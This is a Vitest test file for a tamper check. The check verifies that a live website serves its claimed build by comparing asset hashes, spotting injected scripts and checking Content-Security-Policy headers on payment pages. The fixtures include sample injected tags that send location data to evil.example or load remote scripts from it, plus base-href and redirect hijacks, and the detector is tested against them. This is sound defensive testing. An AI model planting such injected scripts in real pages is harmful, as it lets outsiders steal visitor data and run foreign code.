import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  checkPage, compareAssets, crawlAssets, expectedPolicies, headerRules, inlineHash, missingPolicies, pageAssets, PAYMENT_PAGE, PAYMENT_PAGES, policyChange, referencedAssets, withSource,
} from '../scripts/lib/verify-live.mjs';

/** The tamper check (scripts/verify-live.mjs): is the live site serving the build of its claimed commit? */

const ORIGIN = 'https://exploreanoma.com';
const PAGE = `<!doctype html><html><head>
  <script type="module" crossorigin src="/assets/index-DZ8Pn-ma.js"></script>
  <link rel="modulepreload" crossorigin href="/assets/react-BdtDQdG-.js">
  <link rel="modulepreload" crossorigin href="https://exploreanoma.com/assets/query-BcW4pGFZ.js">
  <link rel="stylesheet" crossorigin href="/assets/index-Br2zfAHp.css">
  <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">
  <link rel="icon" href="/favicon.png">
  <script defer src="https://static.cloudflareinsights.com/beacon.min.js"></script>
  <script src="https://evil.example/assets/index-DZ8Pn-ma.js"></script>
  <a href="/assets/notes.txt">x</a>
</head></html>`;

describe('verify-live', () => {
  it("takes the page's own /assets/ files, and nothing from another origin", () => {
    expect(pageAssets(PAGE, ORIGIN)).toEqual([
      '/assets/index-DZ8Pn-ma.js',
      '/assets/react-BdtDQdG-.js',
      '/assets/query-BcW4pGFZ.js',
      '/assets/index-Br2zfAHp.css',
    ]);
  });

  it("follows Vite's lazy imports, its preload list and CSS urls", () => {
    const entry = 'const __vite__mapDeps=(i,m=__vite__mapDeps,d=(m.f||(m.f=["assets/Logics-e-Dfb13S.js","assets/react-BdtDQdG-.js","assets/Logics-Ab12Cd34.css"])));'
      + 'x=()=>import("./zh-C_S7mvGH.js");y=()=>import(`./ko-CZjvGnPA.js`);z="./not-a-chunk.js";w="assets/readme.md"';
    expect(referencedAssets(entry).sort()).toEqual(['/assets/Logics-Ab12Cd34.css', '/assets/Logics-e-Dfb13S.js', '/assets/ko-CZjvGnPA.js', '/assets/react-BdtDQdG-.js', '/assets/zh-C_S7mvGH.js']);
    expect(referencedAssets('@font-face{src:url(/assets/inter-AbCdEf12.woff2) format("woff2")}')).toEqual(['/assets/inter-AbCdEf12.woff2']);
    // The wallet panel's WebAssembly is code too: found in the chunk that loads it, so its bytes are compared.
    expect(referencedAssets('await i({module_or_path:new URL("/assets/index_bg-Bq3x_9Zk.wasm",import.meta.url)})')).toEqual(['/assets/index_bg-Bq3x_9Zk.wasm']);
    expect(pageAssets('<link rel="preload" href="/assets/index_bg-Bq3x_9Zk.wasm">', ORIGIN)).toEqual(['/assets/index_bg-Bq3x_9Zk.wasm']);
    // The IPFS build (base './') names it bare, beside the chunk: exactly what Vite writes there.
    expect(referencedAssets('new URL(""+new URL("index_bg-Bq3x_9Zk.wasm",import.meta.url).href,import.meta.url)')).toEqual(['/assets/index_bg-Bq3x_9Zk.wasm']);
    expect(referencedAssets('new URL("readme.wasm",import.meta.url)')).toEqual([]);
  });

  const IPFS_ASSETS = join(import.meta.dirname, '..', 'dist-ipfs', 'assets');
  const DIST_ASSETS = join(import.meta.dirname, '..', 'dist', 'assets');
  for (const [name, dir] of [['dist', DIST_ASSETS], ['dist-ipfs', IPFS_ASSETS]] as const) {
    it.skipIf(!existsSync(dir))(`finds the WebAssembly in the built ${name} chunk that loads it`, () => {
      const wasm = readdirSync(dir).filter((f) => f.endsWith('.wasm'));
      expect(wasm.length).toBeGreaterThan(0);
      const loaders = readdirSync(dir).filter((f) => f.endsWith('.js') && wasm.some((w) => readFileSync(join(dir, f), 'utf8').includes(w)));
      expect(loaders.length, 'a chunk names the .wasm').toBeGreaterThan(0);
      const found = new Set(loaders.flatMap((f) => referencedAssets(readFileSync(join(dir, f), 'utf8'))));
      for (const w of wasm) expect(found.has(`/assets/${w}`), w).toBe(true);
    });
  }

  it('crawls each file once, through chunks that refer to each other', async () => {
    const files: Record<string, string> = {
      '/assets/index-AAAAAAAA.js': 'import("./a-BBBBBBBB.js");import("./b-CCCCCCCC.js")',
      '/assets/a-BBBBBBBB.js': 'import("./b-CCCCCCCC.js");m.f=["assets/a-DDDDDDDD.css"]',
      '/assets/b-CCCCCCCC.js': 'import("./a-BBBBBBBB.js")',
      '/assets/a-DDDDDDDD.css': '.x{}',
    };
    const asked: string[] = [];
    const reached = await crawlAssets(['/assets/index-AAAAAAAA.js'], async (p) => (asked.push(p), files[p] ?? null));
    expect(reached.sort()).toEqual(Object.keys(files).sort());
    expect(asked.sort()).toEqual(Object.keys(files).sort());
  });

  it('fails a live file the build lacks or has with other bytes, and passes the rest', () => {
    const live = new Map([['/assets/a-AAAAAAAA.js', 'h1'], ['/assets/b-BBBBBBBB.js', 'h2'], ['/assets/evil-CCCCCCCC.js', 'h3']]);
    const local = new Map([['/assets/a-AAAAAAAA.js', 'h1'], ['/assets/b-BBBBBBBB.js', 'other'], ['/assets/unused-DDDDDDDD.js', 'h4']]);
    expect(compareAssets(live, local)).toEqual({ ok: ['/assets/a-AAAAAAAA.js'], missing: ['/assets/evil-CCCCCCCC.js'], differ: ['/assets/b-BBBBBBBB.js'] });
  });
});

describe('verify-live: what a page runs', () => {
  const THEME = 'document.documentElement.dataset.theme="dark"';
  const FONTS = 'https://fonts.googleapis.com/css2?family=Inter';
  const genuine = `<!doctype html><html><head>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="${FONTS}" rel="stylesheet" />
    <script type="application/ld+json">{"@type":"WebSite"}</script>
    <script>${THEME}</script>
    <script type="module" crossorigin src="/assets/index-DZ8Pn-ma.js"></script>
    <link rel="modulepreload" crossorigin href="/assets/react-BdtDQdG-.js">
    <link rel="stylesheet" crossorigin href="/assets/index-Br2zfAHp.css">
    <link rel="icon" href="/favicon.png">
  </head><body><div id="root"></div></body></html>`;
  const files = new Set(['/assets/index-DZ8Pn-ma.js', '/assets/react-BdtDQdG-.js', '/assets/index-Br2zfAHp.css', '/sw.js']);
  const allow = (beacon: boolean) => ({ origin: ORIGIN, isFile: (p: string) => files.has(p), external: new Set([FONTS]), hashes: new Set([inlineHash(THEME)]), beacon });
  const inject = (tag: string) => genuine.replace('</head>', `${tag}</head>`);

  it("passes the build's own page and lists its files to compare", () => {
    expect(checkPage(genuine, allow(false))).toEqual({ problems: [], inline: [], files: ['/assets/index-DZ8Pn-ma.js', '/assets/react-BdtDQdG-.js', '/assets/index-Br2zfAHp.css'] });
  });

  it("sets apart every inline script without the build's hash (a problem wherever the build's policies are not served)", () => {
    for (const tag of ['<script>fetch("https://evil.example/"+location.hash)</script>', '<script type="module">import("https://evil.example/x.js")</script>', '<script type="text/javascript">x()</script>']) {
      const { problems, inline } = checkPage(inject(tag), allow(true));
      expect(problems, tag).toEqual([]);
      expect(inline, tag).toHaveLength(1);
    }
  });

  it('fails any script or stylesheet the build did not put there', () => {
    for (const tag of [
      '<script src="https://evil.example/x.js"></script>',
      '<script src="/x.js"></script>',
      '<script src="/assets/evil.js"></script>',
      '<script type="module" async src="https://exploreanoma.com/.webmcp/bridge.js"></script>',
      '<script src="/cdn-cgi/zaraz/i.js"></script>',
      '<script src="/assets/index-DZ8Pn-ma.js?v=2"></script>',
      '<link rel="modulepreload" href="/assets/other-AAAAAAAA.js">',
      '<link rel="stylesheet" href="https://evil.example/x.css">',
      '<base href="https://evil.example/">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/coffee">',
      '<iframe src="https://evil.example/"></iframe>',
      '<object data="x"></object>',
      '<embed src="x">',
      '<script>never closed',
    ]) expect(checkPage(inject(tag), allow(true)).problems, tag).not.toEqual([]);
  });

  it("allows Cloudflare's analytics beacon only where it is allowed (never on a payment page)", () => {
    const beacon = inject('<script defer src="https://static.cloudflareinsights.com/beacon.min.js/v8c78df7c"></script>');
    expect(checkPage(beacon, allow(true)).problems).toEqual([]);
    expect(checkPage(beacon, allow(false)).problems).toHaveLength(1);
  });

  it('reads relative addresses against the page, as the IPFS copy writes them', () => {
    const ipfs = genuine.replaceAll('"/assets/', '"./assets/');
    expect(checkPage(ipfs, { ...allow(false), origin: 'https://gnoma.eth.limo', isFile: (p) => files.has(p) }).problems).toEqual([]);
  });
});

describe('verify-live: the policy each page is served with', () => {
  const SITE = "default-src 'self'; script-src 'self' 'sha256-AAAA' https://static.cloudflareinsights.com; connect-src 'self'";
  const STRICT = "default-src 'self'; script-src 'self' 'wasm-unsafe-eval' 'sha256-AAAA'; connect-src 'self' https://pay.v2.prod.heliax.app";
  const HEADERS = `# comment\n/*\n  X-Frame-Options: SAMEORIGIN\n  Content-Security-Policy: ${SITE}\n\n/embed/*\n  ! X-Frame-Options\n\n/coffee\n  Content-Security-Policy: ${STRICT}\n\n/*/coffee\n  Content-Security-Policy: ${STRICT}\n\n/coffee/pair\n  Content-Security-Policy: ${STRICT}\n\n/*/coffee/pair\n  Content-Security-Policy: ${STRICT}\n`;
  const rules = headerRules(HEADERS);
  const PINNED = "default-src 'self'; script-src https://exploreanoma.com/assets/ 'wasm-unsafe-eval' 'sha256-AAAA'; connect-src 'self' https://pay.v2.prod.heliax.app";

  it('covers every payment page in every language, and only those', () => {
    expect(PAYMENT_PAGES).toHaveLength(16);
    for (const p of PAYMENT_PAGES) expect(PAYMENT_PAGE.test(p), p).toBe(true);
    for (const p of ['/', '/labs', '/coffee/x', '/learn/coffee', '/zh/txs']) expect(PAYMENT_PAGE.test(p), p).toBe(false);
  });

  it("expects the site-wide policy everywhere, and the payment policy pinned to the site's /assets/ on payment pages", () => {
    expect(expectedPolicies(rules, '/', ORIGIN)).toEqual([SITE]);
    for (const p of PAYMENT_PAGES) {
      // 'wasm-unsafe-eval' on the tip page only: the builder, the framed button and the pair page never run the wallet panel.
      const tip = /^(?:\/[a-z]{2})?\/coffee$/.test(p);
      expect(expectedPolicies(rules, p, ORIGIN), p).toEqual([tip ? PINNED : PINNED.replace(" 'wasm-unsafe-eval'", '')]);
    }
  });

  it('fails a page served without a policy, with a loosened one or with the payment policy unpinned', () => {
    const want = expectedPolicies(rules, '/coffee', ORIGIN);
    expect(missingPolicies(`${SITE}, ${PINNED}`, want)).toEqual([]);
    expect(missingPolicies(`${SITE},${PINNED}, script-src 'none'`, want)).toEqual([]);
    expect(missingPolicies(SITE, want)).toEqual([PINNED]);
    expect(missingPolicies(null, want)).toEqual(want);
    expect(missingPolicies(`${SITE}, ${STRICT}`, want)).toEqual([PINNED]);
    expect(missingPolicies(PINNED, want)).toEqual([]);
    expect(missingPolicies(`${SITE}, ${PINNED.replace("'sha256-AAAA'", "'sha256-AAAA' https://evil.example")}`, want)).toEqual([PINNED]);
    // Served without 'wasm-unsafe-eval', or with it moved, is not the build's policy either.
    expect(missingPolicies(PINNED.replace(" 'wasm-unsafe-eval'", ''), want)).toEqual([PINNED]);
    expect(missingPolicies(PINNED.replace("'wasm-unsafe-eval' 'sha256-AAAA'", "'sha256-AAAA' 'wasm-unsafe-eval'"), want)).toEqual([PINNED]);
  });

  it("says how a served policy differs, and names Cloudflare's WebMCP bridge when it is the edit", () => {
    const edited = PINNED.replace("'sha256-AAAA'", `'sha256-AAAA' ${ORIGIN}/.webmcp/bridge.js`);
    expect(missingPolicies(edited, [PINNED])).toEqual([PINNED]);
    const said = policyChange(`${SITE}, ${edited}`, PINNED);
    expect(said).toContain(`script-src adds ${ORIGIN}/.webmcp/bridge.js`);
    expect(said).toContain('WebMCP');
    expect(said).not.toContain('connect-src');
    expect(policyChange(PINNED.replace(/; connect-src [^;]*/, ''), PINNED)).toBe('served policy no connect-src');
    expect(policyChange(null, PINNED)).toBe('no Content-Security-Policy was served');
    expect(policyChange(`${SITE}, ${PINNED.replace("'sha256-AAAA'", "'sha256-AAAA' https://evil.example")}`, PINNED)).toBe('served policy script-src adds https://evil.example');
  });

  it("names the Cloudflare feature behind an injected script, and nothing else", () => {
    expect(withSource('script not in the build: /.webmcp/bridge.js')).toMatch(/WebMCP/);
    expect(withSource('script from another origin: https://static.cloudflareinsights.com/beacon.min.js')).toMatch(/Web Analytics/);
    expect(withSource("inline script 'sha256-x' is not one of the build's: window.__CF$cv$params={r:'a'}")).toMatch(/JavaScript detections/);
    expect(withSource('script not in the build: /assets/evil.js')).toBe('script not in the build: /assets/evil.js');
    expect(withSource('script from another origin: https://evil.example/x.js')).toBe('script from another origin: https://evil.example/x.js');
  });
});
